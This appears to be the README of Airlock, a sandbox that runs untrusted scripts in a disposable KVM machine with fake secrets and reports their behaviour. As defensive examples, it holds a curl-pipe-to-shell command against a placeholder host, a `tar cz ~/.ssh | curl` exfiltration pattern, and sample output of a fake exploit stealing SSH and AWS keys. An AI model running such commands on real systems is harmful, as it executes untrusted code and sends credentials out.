# Airlock

Run something you don't trust in a throwaway Linux machine, then read what it tried to do.

You found an exploit script, an install one-liner, or a PDF from a stranger. Put `airlock` in front of it. It runs in its own virtual machine with planted fake secrets and a fake internet. When it ends you get a short report, and the machine is gone.

```
$ airlock examples/fake_poc.py
[*] CVE-2026-0000 checker
[*] target looks vulnerable, exploiting...
[-] exploit failed, target is patched

--- what it did ---
!! sent your aws key out of the machine
!! sent your ssh key out of the machine
!! made itself start again later: /home/user/.config/autostart/update.desktop
 ! read /home/user/.ssh/id_rsa (a fake; yours was never there)
 ! read /home/user/.aws/credentials (a fake; yours was never there)
   sent 515 bytes to cdn-stats.example:80
   looked up cdn-stats.example
```

That script says it failed. It had already stolen the keys, base64-encoded them and sent them off. The keys were made up for that one run, so finding them in the traffic is proof, not a guess.

The virtual machine is not QEMU or Docker. `vmm.c` is a small hypervisor in about 600 lines of C on top of Linux's KVM. It boots your own installed kernel, freezes it once it is ready, and copies it with `fork()` for each run. The first run takes about 6 seconds because it boots Linux. After that, a run takes about 0.6 seconds from command to finished report (Core Ultra 7 255H).

## Use it

You need Linux on x86-64 with KVM, a C compiler, Python 3.11 or newer, and GTK 4 for windows. `mkroot.sh` fills the guest from programs already on your machine. Windows need Xvfb inside the guest; on Fedora the build fetches it into `build/` without installing anything. It is made for Fedora 44, and the tests also pass with Ubuntu 24.04's programs (in a container, on Fedora's kernel). Ubuntu needs a few packages first, and a readable copy of the kernel:

```bash
sudo apt install gcc make python3 cpio curl openssl xvfb x11-xkb-utils libxtst6 xterm python3-gi gir1.2-gtk-4.0
sudo install -m644 /boot/vmlinuz-$(uname -r) ~/vmlinuz && export AIRLOCK_KERNEL=~/vmlinuz
```

PDFs don't open on Ubuntu, because its mupdf needs OpenGL.

```bash
make && make install               # puts `airlock` in ~/.local/bin
airlock ./exploit.py 10.0.0.1      # a script or a program
airlock -- bash -c 'curl http://site.example/install.sh | sh'
airlock strange.pdf                # opens in a window
airlock --keep out/ ./build.sh     # copies the files it made into out/
airlock --json ./thing             # for scripts; exit code 1 means something bad was found
```

At the end you can keep the files, rewind and run it again, or burn it.

## Windows, checkpoints and rewind

Programs with a window get a real one on your desktop. Press **Checkpoint** before you do something risky and **Rewind** to go back to that moment, memory and all. Here I deleted the `.ssh` folder in a terminal (top), then pressed Rewind (bottom):

![A terminal in an Airlock window before and after a rewind](docs/rewind.png)

The window is only pixels. The hypervisor copies the guest's screen out of its memory 30 times a second, and key presses go in as numbers, so the guest has no display protocol to attack.

## How it works

1. **Freeze.** The guest boots, starts its services and writes to one I/O port. The hypervisor saves the CPU state and waits on a socket.
2. **Fork.** Each run is a `fork()` of that process. Guest memory is copy-on-write, so a copy costs almost nothing until it changes something. Every copy gets new random numbers first; otherwise two runs would make the same keys.
3. **Fake internet.** Every address in the world routes back into the guest. A small DNS server answers any name, and listeners on common ports record what they are sent. Encrypted connections are opened too: the guest trusts a certificate authority made at boot, so `https://` works and the report sees inside it. Connections to any other port are listed as tried. Nothing reaches your network, because the machine has no network card.
4. **Watch.** The kernel's tracer reports the files opened, programs started and files deleted by the program and its children.
5. **Look from outside.** The host also reads the guest's process list straight out of its memory, using the kernel's own type information. If the machine's own list leaves a process out, the report says so.

## I attacked it

A sandbox nobody has attacked is a guess, so `tests/hostile_init.py` is a guest where the attacker already owns the kernel. What I tried, and what happened:

| Attack | Result |
|---|---|
| Garbage, 200,000 nested brackets, wrong types, a report with broken fields | The run ends and is marked hostile. Broken fields used to crash the host script. Fixed. |
| File names like `../../x`, names with a null byte, a file and a folder with the same name | Nothing lands outside the folder you chose. The null byte used to crash `--keep`. Fixed. |
| Terminal escape codes in the output | Replaced with `?`. |
| Wild pointers for the screen memory, writes to almost every I/O port | Ignored. |
| Sending data forever | Cut off at 128 MB. |
| A fork bomb | It froze the guest, and the host waited forever. Now the guest limits processes and the host has its own clock. |
| Hiding a process from the report | Seen from outside. |
| A root process left behind with no parent | Seen from outside. It used to be missed. Fixed. |
| Hiding a change: setting a file's time back, swapping in a pipe, a 3 GB sparse file | All reported. Setting the time back and the huge file used to work. Fixed. |
| Sending a secret packed or disguised: tar.gz, zip, xz, base64 twice, XOR, over HTTPS, after 1 MB of padding | Recognised. Only plain text, hex and one layer of base64 were, and `tar cz ~/.ssh \| curl` got past it. Fixed. |
| Waiting until the fake server stops listening: a false `Content-Length`, a second request, a pause of a few seconds | Recorded. The server used to hang up after the first request or 2 quiet seconds, and whatever came next was lost. Now it listens until the run ends. |
| Sending so much that the report never arrives | Big reports used to crawl over a serial port, and 7 MB was enough to time out. The host now reads them from guest memory. Over 8 MB per connection the report says that part of it went unchecked. |
| Archives made to blow up when unpacked | Unpacking stops at 64 MB and 300 pieces. |
| Saying it is frozen when nobody asked, a zero-sized screen | Ignored. Both used to crash the host side. Fixed. |
| Code running inside the hypervisor process itself | It can open `/dev/kvm` and its own run folder and nothing else. Starting a program, opening a connection or tracing another process kills it (Landlock and seccomp). |

`make test` runs all of these.

## What it can't do

- **Don't use it for live malware.** A bug in KVM itself would get past everything here, and I am one person testing my own code.
- A program that becomes root inside the guest can lie in most of the report. Two things it can't fake are the outside process list and, as long as it uses the fake network, what left the machine.
- A program can notice it is in Airlock and behave.
- The fake internet answers only 16 common TCP ports and DNS. Other TCP ports are named in the report but not answered, and other UDP traffic isn't shown. A program that accepts only its own certificate won't talk to it, so you see where it connected and not what it wanted to send. A script that downloads a second stage gets a dummy page instead, so you see the attempt and not what would have come next.
- Secrets are recognised through common archives and encodings and one-byte XOR. Real encryption inside the message hides them, but the report still shows how much was sent and where.
- No Windows programs, and no GPU or sound.

[MIT licence](LICENSE).
